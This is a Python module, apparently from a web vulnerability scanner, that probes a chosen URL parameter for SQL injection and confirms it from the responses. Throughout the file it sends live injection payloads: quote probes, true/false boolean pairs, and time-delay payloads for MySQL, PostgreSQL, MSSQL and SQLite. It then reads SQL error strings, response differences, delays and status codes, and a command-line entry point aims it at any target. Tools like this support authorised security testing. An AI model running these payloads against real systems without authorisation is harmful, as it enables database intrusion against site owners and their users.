"""
Oracle Engine — confirms whether an injection payload actually worked.
Supports GET and POST (JSON / form / raw body).
"""

import re
import time
from difflib import SequenceMatcher

from .request_helper import build_request, send_request


SQL_ERROR_PATTERNS = [
    r"sql syntax", r"sqlite_error", r"mysql_fetch", r"mysqli_",
    r"pg_query", r"ora-\d{5}", r"microsoft ole db",
    r"unclosed quotation mark", r"syntax error at or near",
    r"sqlstate\[", r"invalid query", r"sql command not properly ended",
    r"quoted string not properly terminated", r"unknown column",
    r"you have an error in your sql",
]
SQL_ERROR_RE = re.compile("|".join(SQL_ERROR_PATTERNS), re.IGNORECASE)

SQLI_CHARS = ["'", '"', ";", "--", "#"]
CLOSERS = ["--", "#"]


def _sim(a: str, b: str) -> float:
    if not a and not b:
        return 1.0
    if not a or not b:
        return 0.0
    return SequenceMatcher(None, a, b).ratio()


# ---------- Oracle 1: error-based -------------------------------------
def oracle_error(url, param, payload, method="GET", body=None, content_type=None):
    fu, fb, h = build_request(method, url, param, payload, body, content_type)
    resp, _, err = send_request(method, fu, fb, h)
    if err:
        return {"confirmed": False, "oracle": "error",
                "confidence": 0.0, "evidence": err}
    if resp is None:
        return {"confirmed": False, "oracle": "error",
                "confidence": 0.0, "evidence": "request failed"}
    body_text = resp.text or ""
    m = SQL_ERROR_RE.search(body_text)
    if m:
        return {"confirmed": True, "oracle": "error",
                "confidence": 0.95,
                "evidence": f"SQL error: {m.group(0)!r}"}
    return {"confirmed": False, "oracle": "error",
            "confidence": 0.0, "evidence": "no SQL error in response"}


# ---------- Oracle 2: boolean-based -----------------------------------
def oracle_boolean(url, param, true_payload, false_payload,
                   method="GET", body=None, content_type=None):
    fu_t, fb_t, h_t = build_request(method, url, param, true_payload, body, content_type)
    resp_t, _, err_t = send_request(method, fu_t, fb_t, h_t)
    if err_t:
        return {"confirmed": False, "oracle": "boolean",
                "confidence": 0.0, "evidence": err_t}
    if resp_t is None:
        return {"confirmed": False, "oracle": "boolean",
                "confidence": 0.0, "evidence": "request failed"}

    fu_f, fb_f, h_f = build_request(method, url, param, false_payload, body, content_type)
    resp_f, _, err_f = send_request(method, fu_f, fb_f, h_f)
    if err_f:
        return {"confirmed": False, "oracle": "boolean",
                "confidence": 0.0, "evidence": err_f}
    if resp_f is None:
        return {"confirmed": False, "oracle": "boolean",
                "confidence": 0.0, "evidence": "request failed"}

    if resp_t.status_code != resp_f.status_code:
        return {"confirmed": True, "oracle": "boolean",
                "confidence": 0.85,
                "evidence": f"status diff: {resp_t.status_code} vs {resp_f.status_code}"}

    sim = _sim(resp_t.text or "", resp_f.text or "")
    if sim < 0.98:
        return {"confirmed": True, "oracle": "boolean",
                "confidence": 0.8,
                "evidence": f"response bodies differ (similarity={sim:.2f})"}

    return {"confirmed": False, "oracle": "boolean",
            "confidence": 0.0, "evidence": "responses identical"}


# ---------- Oracle 3: time-based --------------------------------------
TIME_BASED_PAYLOADS = {
    "mysql":    "'; SELECT SLEEP(5);--",
    "sqlite":   "'; SELECT randomblob(100000000);--",
    "postgres": "'; SELECT pg_sleep(5);--",
    "mssql":    "'; WAITFOR DELAY '0:0:5';--",
}


def oracle_time(url, param, dbms="sqlite", threshold=3.0,
                method="GET", body=None, content_type=None):
    payload = TIME_BASED_PAYLOADS.get(dbms.lower(),
                                       TIME_BASED_PAYLOADS["sqlite"])
    fu, fb, h = build_request(method, url, param, payload, body, content_type)
    resp, elapsed, err = send_request(method, fu, fb, h, timeout=20)
    if err:
        return {"confirmed": False, "oracle": "time",
                "confidence": 0.0, "evidence": err}
    if resp is None:
        return {"confirmed": False, "oracle": "time",
                "confidence": 0.0, "evidence": "request failed"}

    if elapsed >= threshold:
        return {"confirmed": True, "oracle": "time",
                "confidence": 0.85,
                "evidence": f"delay: {elapsed:.1f}s (threshold {threshold}s)"}

    return {"confirmed": False, "oracle": "time",
            "confidence": 0.0,
            "evidence": f"no delay (elapsed {elapsed:.1f}s)"}


# ---------- Oracle 4: content-diff ------------------------------------
def oracle_content_diff(url, param, payload,
                        method="GET", body=None, content_type=None):
    """Confirm ONLY if the full payload string appears verbatim.

    Removed the weak 'quotes in body' heuristic — caused false positives.
    """
    fu, fb, h = build_request(method, url, param, payload, body, content_type)
    resp, _, err = send_request(method, fu, fb, h)
    if err:
        return {"confirmed": False, "oracle": "content_diff",
                "confidence": 0.0, "evidence": err}
    if resp is None:
        return {"confirmed": False, "oracle": "content_diff",
                "confidence": 0.0, "evidence": "request failed"}

    body_text = resp.text or ""
    if payload in body_text:
        return {"confirmed": True, "oracle": "content_diff",
                "confidence": 0.7,
                "evidence": "payload reflected verbatim in response"}

    return {"confirmed": False, "oracle": "content_diff",
            "confidence": 0.0, "evidence": "payload not reflected"}


# ---------- Oracle 5: status-diff (with SQLi-aware guards) ------------
def oracle_status_diff(url, param, payload_a, payload_b,
                       method="GET", body=None, content_type=None):
    """Compare status codes with guards against false positives.

    Guards:
      - 403 = WAF → reject
      - 429 = rate limit → reject
      - 500 with SQL error text → confirm
      - 500 without SQL error text → confirm ONLY if SQLi-aware heuristic:
            * 500 payload contains SQLi chars, AND
            * other payload is properly closed (-- or #)
    """
    fu_a, fb_a, h_a = build_request(method, url, param, payload_a, body, content_type)
    resp_a, _, err_a = send_request(method, fu_a, fb_a, h_a)
    if err_a:
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0, "evidence": err_a}
    if resp_a is None:
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0, "evidence": "request failed"}

    fu_b, fb_b, h_b = build_request(method, url, param, payload_b, body, content_type)
    resp_b, _, err_b = send_request(method, fu_b, fb_b, h_b)
    if err_b:
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0, "evidence": err_b}
    if resp_b is None:
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0, "evidence": "request failed"}

    sa, sb = resp_a.status_code, resp_b.status_code

    if sa == sb:
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0, "evidence": "same status code"}

    if 403 in (sa, sb):
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0,
                "evidence": f"possible WAF: {sa} vs {sb} (403)"}

    if 429 in (sa, sb):
        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0,
                "evidence": f"possible rate limit: {sa} vs {sb} (429)"}

    if 500 in (sa, sb):
        err_resp = resp_a if sa == 500 else resp_b
        err_payload = payload_a if sa == 500 else payload_b
        other_payload = payload_b if sa == 500 else payload_a

        if SQL_ERROR_RE.search(err_resp.text or ""):
            return {"confirmed": True, "oracle": "status_diff",
                    "confidence": 0.75,
                    "evidence": f"status: {sa} vs {sb} + SQL error text"}

        err_has_sqli = any(c in err_payload for c in SQLI_CHARS)
        other_closed = any(c in other_payload for c in CLOSERS)
        if err_has_sqli and other_closed:
            return {"confirmed": True, "oracle": "status_diff",
                    "confidence": 0.6,
                    "evidence": f"status: {sa} vs {sb} (SQLi heuristic)"}

        return {"confirmed": False, "oracle": "status_diff",
                "confidence": 0.0,
                "evidence": f"500 without SQL error text ({sa} vs {sb})"}

    return {"confirmed": True, "oracle": "status_diff",
            "confidence": 0.7,
            "evidence": f"status: {sa} vs {sb}"}


# ---------- High-level: confirm SQLi -----------------------------------
def _is_transport_failure(result: dict) -> bool:
    """True when an oracle could not complete its HTTP request."""
    evidence = str(result.get("evidence") or "").lower()
    return evidence.startswith(("blocked", "network:", "too many redirects", "redirect handling")) or evidence == "request failed"


def confirm_sqli(url, param, method="GET", body=None, content_type=None):
    base = "1"

    r = oracle_error(url, param, f"{base}'",
                     method=method, body=body, content_type=content_type)
    if _is_transport_failure(r):
        return {"confirmed": False, "oracle": "blocked" if str(r["evidence"]).lower().startswith("blocked") else "error",
                "confidence": 0.0, "evidence": r["evidence"]}
    if r["confirmed"]:
        return r

    r = oracle_boolean(url, param,
                       f"{base}' AND '1'='1",
                       f"{base}' AND '1'='2",
                       method=method, body=body, content_type=content_type)
    if _is_transport_failure(r):
        return {"confirmed": False, "oracle": "blocked" if str(r["evidence"]).lower().startswith("blocked") else "error",
                "confidence": 0.0, "evidence": r["evidence"]}
    if r["confirmed"]:
        return r

    r = oracle_time(url, param, dbms="sqlite", threshold=3.0,
                    method=method, body=body, content_type=content_type)
    if _is_transport_failure(r):
        return {"confirmed": False, "oracle": "blocked" if str(r["evidence"]).lower().startswith("blocked") else "error",
                "confidence": 0.0, "evidence": r["evidence"]}
    if r["confirmed"]:
        return r

    r = oracle_status_diff(url, param,
                           f"{base}'", f"{base}' AND 1=2--",
                           method=method, body=body, content_type=content_type)
    if _is_transport_failure(r):
        return {"confirmed": False, "oracle": "blocked" if str(r["evidence"]).lower().startswith("blocked") else "error",
                "confidence": 0.0, "evidence": r["evidence"]}
    if r["confirmed"]:
        return r

    return {"confirmed": False, "oracle": "none",
            "confidence": 0.0, "evidence": "all oracles returned negative"}


if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("usage: python -m core.oracle_engine <url> [param] "
              "[--method POST --body '...' --content-type ...]")
        sys.exit(1)

    args = sys.argv[1:]
    target = args[0]
    param = None
    method = "GET"
    body = None
    content_type = None

    i = 1
    while i < len(args):
        a = args[i]
        if a == "--method":
            method = args[i + 1]; i += 2
        elif a == "--body":
            body = args[i + 1]; i += 2
        elif a == "--content-type":
            content_type = args[i + 1]; i += 2
        elif not a.startswith("--") and param is None:
            param = a; i += 1
        else:
            i += 1

    if not param:
        print("param is required")
        sys.exit(1)

    print(f"Oracle analysis on: {target}")
    print(f"Method: {method}  |  param: {param}\n")

    r = confirm_sqli(target, param, method=method, body=body, content_type=content_type)
    status = "✅ CONFIRMED" if r["confirmed"] else "❌ NOT CONFIRMED"
    print(f"  {status}  ({r['oracle']})  confidence={r['confidence']:.0%}")
    print(f"  evidence: {r['evidence']}")